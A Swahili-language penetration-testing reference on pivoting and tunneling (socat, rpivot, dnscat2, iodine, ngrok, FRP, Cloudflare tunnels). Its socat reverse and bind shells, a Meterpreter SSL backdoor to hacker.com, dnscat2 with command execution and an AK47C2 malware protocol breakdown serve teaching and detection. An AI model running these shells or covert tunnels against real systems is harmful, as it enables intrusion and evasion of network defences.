Rpivot huanzisha handaki la kurudi nyuma kutoka kwa mwathiriwa na kufichua proksi ya SOCKS4 kwenye anwani ya loopback ya mshambuliaji; README yake pia inaeleza vitambulisho vya proksi ya NTLM na chaguo za heshi.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Kupitia **proksi ya NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat huunganisha aina za anwani kama vile `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL`, na `PROXY`; mifano iliyo hapa chini inaunganisha ncha hizo zilizoandikwa kwenye nyaraka.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Shell ya kusikiliza

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ya kurejesha muunganisho

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port kupitia socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter kupitia SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Unaweza kupitisha **proksi isiyohitaji uthibitishaji** kwa kutumia aina ya anwani ya `PROXY` iliyoandikwa kwenye nyaraka za socat kwa kutekeleza mstari huu badala ya mstari uliotangulia kwenye dashibodi ya mwathiriwa.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Mfereji wa SSL Socat

**Dashibodi ya /bin/sh**

Unda vyeti pande zote mbili: Mteja na Seva

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Port2Port ya mbali

Unganisha mlango wa SSH wa ndani (22) na mlango wa 443 wa seva pangishi ya mshambuliaji

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink ni zana ya PuTTY ya kuunganisha kupitia mstari wa amri, yenye chaguo za usambazaji wa SSH zinazofanana na `ssh`.<sup>[[22]](#references)</sup>

Tumia herufi kubwa `-P` kwa mlango wa SSH. `-pw` imehifadhiwa kwa ajili ya uoanifu, lakini huonyesha nenosiri kwenye orodha ya michakato; inapowezekana, pendelea uthibitishaji kwa ufunguo au `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Kwa kuwa programu hii ya jozi itatekelezwa kwenye kompyuta ya mwathiriwa na ni mteja wa SSH, fungua huduma ya SSH na mlango kwa muunganisho wa kurudi nyuma; mfano ufuatao unatumia `-R` kusambaza mlango unaofikika ndani hadi kwenye mashine ya mshambuliaji.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## <span class="translation-source-anchor" id="windows-netsh"></span>netsh ya Windows

### Port2Port

Tumia muktadha wenye ruhusa zinazohitajika na seva pangishi unapounda au kubadilisha sheria endelevu za `portproxy`. Microsoft inaandika nyaraka za miundo ya kuongeza, kuonyesha na kufuta `v4tov4` inayotumika hapa chini.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Kusambaza `portproxy` kupitia kazi iliyoratibiwa

Vitambulisho vya msimamizi vinapopatikana, utekelezaji wa mbali wa Kipanga Kazi unaweza kusakinisha sheria asilia ya usambazaji bila kupakia kifaa maalumu cha relay. Kwa mfano, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) inaweza kusanidi sehemu ya kupitishia trafiki isikilize kwenye TCP/443 na kuelekeza muunganisho kwenye huduma ya ndani ya SMB.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Sheria hii ni endelevu, kwa hiyo ihesabu kwa kutumia `netsh interface portproxy show v4tov4` na uiondoe mwenyewe baada ya kuijaribu. Kumbuka kwamba `portproxy` husambaza trafiki pekee; ngome ya seva pangishi lazima pia iruhusu mlango wa kusikilizia.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Ufichaji wa bandari unaotegemea chanzo kwa kutumia WinDivert

Ikiwa na ufikiaji wa msimamizi ili kupakia kiendeshi cha pakiti, programu hasidi ya Windows inaweza kuweka msikilizaji wake kwenye bandari ya juu ya ndani huku ikiwasilisha bandari ya huduma iliyopo kwa kidhibiti kilichochaguliwa. Katika usanifu wa WinDivert ulioripotiwa, kichujio cha trafiki inayoingia kililingana na **zote mbili** bandari ya TCP ya lengwa la umma na anwani ya IP ya chanzo iliyosanidiwa, kikaelekeza upya lengwa kwa msikilizaji wa ndani wa mlango wa nyuma, na kikaelekeza upya bandari za chanzo za trafiki inayotoka kwenye bandari ya huduma ya umma. Tofauti na `netsh portproxy` au [uelekezaji upya wa PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) wa jumla, kichujio hiki huacha bandari ya umma ikipatikana kwa huduma halali kwa anwani nyingine za chanzo.<sup>[[68]](#references)</sup>

Programu hasidi ilikagua miunganisho iliyoelekezwa upya kwa `0x11223344`; ni vipindi vilivyolingana pekee vilivyofikishwa kwenye uchakataji wa amri. Ilielekeza vipindi visivyolingana kwenye huduma halisi kwenye `127.0.0.1:<external_port>`, kwa hivyo kichochezi kisicho sahihi hakipaswi kuharibu huduma. Mchoro huu unahitaji kiendeshi, msikilizaji wa ndani, uchujaji wa chanzo, uandikaji upya wa milango **wa pande zote mbili** , na njia mbadala inayofanya kazi; kuandika upya pakiti zinazoingia pekee hakungehifadhi mlango wa nje uliotarajiwa katika majibu.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP na Proxifier

Unahitaji kuwa na **ufikiaji wa RDP kwenye mfumo**.\
Pakua:

SocksOverRDP hutumia Vituo Pepe Vinavyobadilika vya Eneo-kazi la Mbali kubeba muunganisho wa SOCKS5 kupitia kipindi cha RDP kilichopo; programu-jalizi ya mteja husikiliza kwenye `127.0.0.1:1080`, huku kipengele cha seva kikiendeshwa kwenye lengwa la RDP.<sup>[[25]](#references)</sup>

1. [Faili za jozi za SocksOverRDP za x64](https://github.com/nccgroup/SocksOverRDP/releases) - Zana hii hutumia `Dynamic Virtual Channels` (`DVC`) kutoka kwenye kipengele cha Huduma ya Eneo-kazi la Mbali cha Windows. DVC inahusika na **kupitisha paketi kupitia muunganisho wa RDP**.
2. [Faili ya jozi inayobebeka ya Proxifier](https://www.proxifier.com/download/#win-tab)

Kwenye kompyuta yako ya mteja, pakia **`SocksOverRDP-Plugin.dll`** kama ifuatavyo:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Sasa tunaweza **kuunganisha** kwenye **mashine ya mwathiriwa** kupitia **RDP** kwa kutumia **`mstsc.exe`**, na tunapaswa kupokea **ujumbe** unaosema kuwa **programu-jalizi ya SocksOverRDP imewashwa**, nayo **itasikiliza** kwenye **127.0.0.1:1080**.

**Unganisha** kupitia **RDP** na upakie kisha utekeleze faili la programu ya `SocksOverRDP-Server.exe` kwenye mashine ya mwathiriwa:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Sasa, thibitisha kwenye mashine yako (ya mshambuliaji) kwamba mlango wa 1080 unasikiliza:

```
netstat -antb | findstr 1080
```

Sasa unaweza kutumia [**Proxifier**](https://www.proxifier.com/) kuelekeza trafiki kupitia mlango huo.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Uwindaji wa chaneli pepe za RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) ni handaki lingine la chaneli pepe ya RDP; jina lake chaguomsingi la chaneli ni `rdp2tcp`, ingawa mwendeshaji anaweza kuchagua jina tofauti.<sup>[[56]](#references)</sup> Uundaji na ufungaji wa chaneli hurekodiwa katika `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` kama vitambulisho vya matukio **132** na **148**. Tafuta `rdp2tcp` na majina ya chaneli yasiyo ya kawaida/ya nasibu, kisha yalinganishe na chaneli zinazotarajiwa kama vile `XPSRD`, `cliprdr`, na `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Kuelekeza programu za GUI za Windows kupitia proksi

Unaweza kufanya programu za GUI za Windows zitembelee tovuti kupitia proksi kwa kutumia [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
Katika **Profile -> Proxy Servers** , ongeza IP na mlango wa seva ya SOCKS.\
Katika **Profile -> Proxification Rules** , ongeza jina la programu ya kuelekeza kupitia proksi na miunganisho ya IP unazotaka kuelekeza kupitia proksi; kanuni za Proxifier zinaweza kulinganisha programu, seva pangishi lengwa na milango.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Kupitisha handaki kupitia proksi ya NTLM

Zana iliyotajwa awali, **Rpivot**, inaweza kupitisha trafiki kupitia proksi inayothibitisha kwa NTLM. **OpenVPN** pia inaweza kuelekeza trafiki kupitia proksi kama hiyo ikiwa imesanidiwa kwa faili ya uthibitishaji na mbinu ya NTLMv2; huku ni kupita kupitia proksi, si kukwepa uthibitishaji wa proksi.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm huthibitisha utambulisho kwenye proksi za NTLM za juu ya mkondo, hufungua milango ya kusikilizia ya ndani, na inaweza kuunganisha mlango wa handaki ya ndani na huduma lengwa; kisha wateja wanaweza kutumia mlango huo wa ndani.<sup>[[29]](#references)</sup>\
Kwa mfano, mlango huo wa kuelekeza ni 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Sasa, ukiisanidi kwa mfano huduma ya **SSH** kwenye mashine ya mwathiriwa isikilize kwenye mlango wa 443, unaweza kuiunganisha kupitia mlango wa 2222 wa mshambuliaji.<sup>[[29]](#references)</sup>\
Unaweza pia kutumia **meterpreter** inayounganisha kwenye localhost:443 huku mshambuliaji akisikiliza kwenye mlango wa 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) ni zana ya Microsoft ya .NET ya kutengeneza proksi ya kurudi nyuma. Unaweza kuipata hapa: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Uwekaji handaki wa DNS

### <span class="translation-source-anchor" id="iodine"></span>Iodini

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine huunda handaki la IPv4 kupitia maswali ya DNS na hutumia violesura vya TUN; usanidi ulioandikwa unahitaji ruhusa zinazohitajika ili kuunda violesura hivyo kwenye ncha zote mbili.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Usafirishaji wa DNS una gharama ya ziada kubwa kuliko TCP ya moja kwa moja na kwa kawaida huwa wa polepole; unaweza kuunda muunganisho wa SSH uliobanwa kupitia handaki hili kwa kutumia:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Pakua hapa**](https://github.com/iagox86/dnscat2).

Dnscat2 huanzisha njia ya mawasiliano ya amri na udhibiti iliyosimbwa kwa njia fiche kupitia DNS; amri za seva na mteja hapa chini zinafuata matumizi yaliyorekodiwa.<sup>[[32]](#references)</sup>

Ikiwa badala yake una rekodi ya **utoaji wa data wa DNSCat ambao haujasimbwa kwa njia fiche**, angalia [Uchanganuzi wa PCAP ya DNSCat na urejeshaji wa mtiririko](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Mchakato huo wa uchunguzi wa kidijitali una mahitaji tofauti ya awali na yale ya kusanidi handaki lililosimbwa kwa njia fiche.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**Katika PowerShell**

Unaweza kutumia [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) kuendesha mteja wa dnscat2 katika PowerShell; faili yake ya README inaeleza vigezo vya `Start-Dnscat2` vilivyoonyeshwa hapa chini.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Kuelekeza upya bandari kwa dnscat**

Amri ya mwingiliano ya dnscat2 ya `listen` huunganisha kisikilizaji cha ndani na seva pangishi na bandari ya mbali.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Badilisha DNS ya proxychains

Proxychains-ng huingilia miunganisho ya TCP iliyounganishwa kwa nguvu na haiwezi kusafirisha UDP au ICMP; uelekezaji wa DNS kupitia proksi unaweza kusanidiwa, kwa hiyo kagua `proxychains.conf` iliyosakinishwa na zana saidizi ya utatuzi wa majina badala ya kudhani kuwa kuna seva ya umma isiyobadilika. Hati za zamani za `proxyresolv` hufichua `PROXY_DNS_SERVER` kwa ajili ya kuchagua seva ya utatuzi wa majina; tumia seva inayoweza kufikiwa kutoka kwenye sehemu ya kuingilia ikiwa majina ya ndani yanahitajika.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Vichuguu katika Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>C2 maalum ya DNS TXT / HTTP JSON (AK47C2)

Mhusika Storm-2603 aliunda **C2 ya njia mbili ("AK47C2")** inayotumia vibaya *trafiki ya kutoka tu* ya **DNS** na **HTTP POST ya kawaida** – itifaki mbili ambazo mara chache huzuiwa kwenye mitandao ya kampuni.<sup>[[2]](#references)</sup>

1. **Hali ya DNS (AK47DNS)**
   • Hutengeneza SessionID ya nasibu yenye herufi 5 (k.m. `H4T14`).  
   • Huongeza `1` mwanzoni kwa ajili ya *maombi ya kazi* au `2` kwa ajili ya *matokeo* , kisha huunganisha sehemu tofauti (bendera, SessionID, jina la kompyuta).  
   • Kila sehemu **husimbwa kwa XOR kwa kutumia ufunguo wa ASCII `VHBD@H`**, hubadilishwa kuwa mfumo wa heksadesimali na kuunganishwa kwa nukta – kisha mwisho huongezwa kikoa kinachodhibitiwa na mshambuliaji:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Maombi hutumia `DnsQuery()` kwa rekodi za **TXT** (na **MG** kama mbadala).  
   • Jibu linapozidi baiti 0xFF, mlango wa nyuma **hugawa vipande** data katika sehemu za baiti 63 na kuingiza alama:
     `s<SessionID>t<TOTAL>p<POS>` ili seva ya C2 iweze kuzipanga upya.

2. **Hali ya HTTP (AK47HTTP)**
   • Huunda bahasha ya JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Kifurushi kizima husimbwa kwa XOR kwa kutumia `VHBD@H` → hubadilishwa kuwa heksadesimali → hutumwa kama kiini cha **`POST /`** chenye kichwa `Content-Type: text/plain`.
   • Jibu hufuata usimbaji huohuo na sehemu ya `cmd` hutekelezwa kwa `cmd.exe /c <command> 2>&1`.

Vidokezo kwa timu ya ulinzi
• Tafuta **maswali yasiyo ya kawaida ya TXT** ambayo lebo yake ya kwanza ina mfuatano mrefu wa heksadesimali na huishia kila mara kwenye kikoa kimoja adimu.  
• Ufunguo wa XOR usiobadilika unaofuatwa na heksadesimali ya ASCII ni rahisi kugundua kwa YARA: `6?56484244?484` (`VHBD@H` katika heksadesimali).  
• Kwa HTTP, weka alama kwa viini vya POST vya text/plain ambavyo vina heksadesimali pekee na idadi ya baiti inayogawanyika kwa mbili.

{{#note}}
Kila lebo ya kikoa kidogo kwenye njia hii hubaki ndani ya kikomo cha DNS cha okteti 63, lakini kufuata itifaki pekee hakuifanyi isionekane; vikoa adimu, lebo ndefu za heksadesimali na wingi wa maswali bado ni viashiria vya ugunduzi.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Uchimbaji wa handaki la ICMP

### <span class="translation-source-anchor" id="hans"></span>Yake

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans inaeleza handaki la IPv4 kupitia ICMP kwa kutumia kifaa cha TUN na maombi ya mwangwi ya ICMP; usanidi huo unahitaji ruhusa za kutosha kuunda kiolesura.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Pakua hapa**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng husafirisha miunganisho ya TCP kupitia ICMP na hutumia chaguo za `-p`, `-l`, `-r`, na `-R` zilizoonyeshwa hapa chini kwa proksi, kisikilizaji cha ndani, seva pangishi lengwa na mlango lengwa.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) ni wakala wa kuweka huduma za mtandao za ndani mtandaoni kupitia handaki salama; CLI yake inaandika kuhusu vituo vya URL vya HTTP, TCP na faili, na jina la seva pangishi la kituo lililochapishwa linaweza kutofautiana kulingana na kituo na akaunti.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Usakinishaji

- Fungua akaunti: https://ngrok.com/signup
- Pakua mteja:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Matumizi ya msingi

**Nyaraka:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Wakala pia hutumia chaguo za uthibitishaji na TLS inapohitajika.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Kuweka handaki la TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Kufichua faili kwa kutumia HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Kukagua miito ya HTTP

_Inafaa kwa XSS, SSRF, SSTI ..._\
Wakala wa kujitegemea hufichua kiolesura chake cha ukaguzi wa HTTP kwenye `http://127.0.0.1:4040` kwa chaguomsingi; kiolesura hiki ni cha trafiki ya HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Kuweka handaki la huduma ya ndani ya HTTP

Chaguo la `--host-header=rewrite` huandika upya kichwa cha HTTP cha `Host` kinachoelekezwa kwenye seva ya juu ili kilingane na huduma ya ndani.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Mfano rahisi wa usanidi wa ngrok.yaml

Hii hutumia Ngrok Agent Config v2; handaki zenye majina hutumia `proto` na `addr` na huanzishwa kwa `ngrok start`.<sup>[[42]](#references)</sup> Hufungua handaki 3:

- 2 za TCP
- 1 ya HTTP yenye uwasilishaji wa faili tuli kutoka /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Vichuguu vya Wasanidi vya Microsoft

Microsoft Dev Tunnels inaweza kuchapisha huduma ya ndani inayotegemea TCP kupitia miundombinu ya relay ya Microsoft. CLI ya seva pangishi huunda handaki la kutoka, huku `devtunnel connect` ikiunda upya mlango uliopangishwa kwenye mteja; handaki huhitaji uthibitishaji kwa chaguomsingi isipokuwa vidhibiti vya ufikiaji vililegezewe kimakusudi.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Hii inaweza kufichua RDP kupitia `*.devtunnels.ms` bila kufungua msikilizaji mpya wa miunganisho inayoingia kwenye mpaka wa mtandao. Inaweza pia kuunganishwa na handaki la chaneli pepe la RDP kama vile `rdp2tcp`, na kugeuza kipindi cha RDP kuwa njia ya hatua ya pili ya kupitisha trafiki holela ya TCP.<sup>[[58]](#references)</sup>

Kwa ufuatiliaji wa vitisho, linganisha utekelezaji wa CLI ya Dev Tunnels na trafiki ya DNS/TLS kwenda `*.devtunnels.ms` pamoja na matukio yasiyotarajiwa ya chaneli pepe za RDP. Handaki lililoidhinishwa si salama kwa sababu tu linatumia relay inayomilikiwa na Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Handaki ya Cloudflare)

Kiunganishi cha Cloudflare Tunnel, `cloudflared`, huanzisha miunganisho ya kutoka nje; programu zilizochapishwa zinaweza kuelekeza HTTP, HTTPS, TCP, SSH na RDP, ilhali handaki za haraka zimekusudiwa kwa uundaji wa HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Amri fupi ya kuanzisha handaki la haraka

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Chanzo cha SOCKS5 (hali ya zamani)

Bendera ya zamani ya `--socks5` huiambia `cloudflared` kwamba chanzo cha ndani kinatumia SOCKS5; haifungui kisikilizaji cha ndani cha SOCKS5. Kwa handaki linalosimamiwa, `originRequest.proxyType: socks` husanidi ushughulikiaji wa chanzo cha SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Handaki zinazoendelea zenye DNS

Usanidi wa handaki inayosimamiwa ndani hutumia vitufe vya herufi ndogo `tunnel`, `credentials-file` na `url` kama inavyoonyeshwa hapa chini.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Anzisha kiunganishi:

```bash
cloudflared tunnel run mytunnel
```

Kiunganishi huanzisha miunganisho ya kutoka nje na, kwa chaguomsingi, hujadiliana kuhusu QUIC huku kikiwa na HTTP/2 kama njia mbadala; usidhani kwamba kila usanidi hutumia TCP/443. Kiendeshe kwa ruhusa zinazohitajika tu na usanidi wako.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (Proksi ya Kinyume ya Haraka)

[`frp`](https://github.com/fatedier/frp) ni proksi ya kinyume iliyoandikwa kwa Go inayotumia **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX na XTCP**. XTCP hutumia upenyezaji wa mashimo wa P2P, ambao mafanikio yake hutegemea NAT. Kuanzia **v0.53.0** , inaweza kufanya kazi kama **Lango la Handaki la SSH**, hivyo mashine lengwa inaweza kutumia kiteja cha kawaida cha OpenSSH bila programu ya `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Handaki ya kawaida ya TCP ya kinyume

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Kutumia lango jipya la SSH (bila programu ya frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

